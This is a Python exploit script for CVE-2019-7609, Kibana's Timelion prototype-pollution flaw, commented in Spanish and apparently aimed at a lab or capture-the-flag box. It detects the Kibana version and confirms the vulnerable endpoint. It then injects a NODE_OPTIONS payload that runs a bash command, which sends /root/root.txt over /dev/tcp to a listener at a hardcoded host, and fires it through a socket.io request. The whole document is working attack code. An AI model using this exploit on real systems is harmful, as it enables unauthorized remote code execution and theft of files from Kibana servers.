#!/usr/bin/env python
# coding:utf-8
# Adaptado de LandGrey/CVE-2019-7609 - usando json.dumps para escapado correcto
import re, sys, time, traceback, json, requests
from distutils.version import StrictVersion

TARGET = 'http://10.80.173.184:5601'
LHOST = '192.168.130.56'
LPORT = '8080'

version = None

def get_kibana_version(url):
    global version
    headers = {
        'Referer': url,
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:62.0) Gecko/20100101 Firefox/62.0',
    }
    url = "{}{}".format(url.rstrip("/"), "/app/kibana")
    r = requests.get(url, verify=False, headers=headers, timeout=30)
    patterns = ['&quot;version&quot;:&quot;(.*?)&quot;,', '"version":"(.*?)",']
    for pattern in patterns:
        match = re.findall(pattern, r.text)
        if match:
            version = match[0]
            return match[0]
    return '9.9.9'

def version_compare(standard_version, compare_version):
    try:
        sc1 = StrictVersion(standard_version[0])
        sc2 = StrictVersion(standard_version[1])
        cc = StrictVersion(compare_version)
    except ValueError:
        return False
    if sc1 > cc or (StrictVersion("6.0.0") <= cc and sc2 > cc):
        return True
    return False

def verify(url):
    if not version or not version_compare(["5.6.15", "6.6.1"], version):
        return False
    headers = {
        'Content-Type': 'application/json;charset=utf-8',
        'Referer': url,
        'kbn-version': version,
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:62.0) Gecko/20100101 Firefox/62.0',
    }
    data = '{"sheet":[".es(*)"],"time":{"from":"now-1m","to":"now","mode":"quick","interval":"auto","timezone":"Asia/Shanghai"}}'
    url = "{}{}".format(url.rstrip("/"), "/api/timelion/run")
    r = requests.post(url, data=data, verify=False, headers=headers, timeout=20)
    if r.status_code == 200 and 'application/json' in r.headers.get('content-type', '') and '"seriesList"' in r.text:
        return True
    return False

def read_root(target, ip, port):
    global version
    # Comando: leer /root/root.txt y enviarlo al listener TCP
    cmd = "cat /root/root.txt > /dev/tcp/%s/%s" % (ip, port)
    # Payload Timelion exacto del CVE-2019-7609 (prototype pollution)
    timelion_expr = ('.es(*).props(label.__proto__.env.AAAA='
                     '"require(\\"child_process\\").exec(\\"bash -c \\''
                     + cmd + "\\'');process.exit()//')"
                     ".props(label.__proto__.env.NODE_OPTIONS='--require /proc/self/environ')")
    
    body = {"sheet": [timelion_expr],
            "time": {"from": "now-15m", "to": "now", "mode": "quick", "interval": "10s", "timezone": "Asia/Shanghai"}}
    data = json.dumps(body)
    
    print('[*] Payload Timelion:', timelion_expr[:200], '...')
    print('[*] JSON enviado:', data[:200], '...')
    
    headers = {
        'Content-Type': 'application/json;charset=utf-8',
        'kbn-version': version,
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:62.0) Gecko/20100101 Firefox/62.0',
    }
    url = "{}{}".format(target.rstrip("/"), "/api/timelion/run")
    r1 = requests.post(url, data=data, verify=False, headers=headers, timeout=20)
    print('[*] Exploit enviado. HTTP', r1.status_code, '|', r1.text[:300])
    if r1.status_code == 200:
        trigger_url = "{}{}".format(target.rstrip("/"), "/socket.io/?EIO=3&transport=polling&t=MtjhZoM")
        new_headers = headers
        new_headers.update({'kbn-xsrf': 'professionally-crafted-string-of-text'})
        r2 = requests.get(trigger_url, verify=False, headers=new_headers, timeout=20)
        print('[*] Trigger socket.io HTTP', r2.status_code, '|', r2.text[:200])
        time.sleep(5)
        return True
    return False

if __name__ == "__main__":
    target = TARGET.rstrip('/')
    if "://" not in target:
        target = "http://" + target
    try:
        v = get_kibana_version(target)
        print('[*] Kibana version:', v)
        result = verify(target)
        if result:
            print('[+] CVE-2019-7609 confirmada')
            ok = read_root(target, LHOST, LPORT)
            if ok:
                print('[+] Comando enviado. Revisa el listener en', LHOST, ':', LPORT)
            else:
                print('[-] No se pudo ejecutar el comando')
        else:
            print('[-] Vulnerabilidad no confirmada')
    except Exception as e:
        print('[-] Error:', e)
        traceback.print_exc()
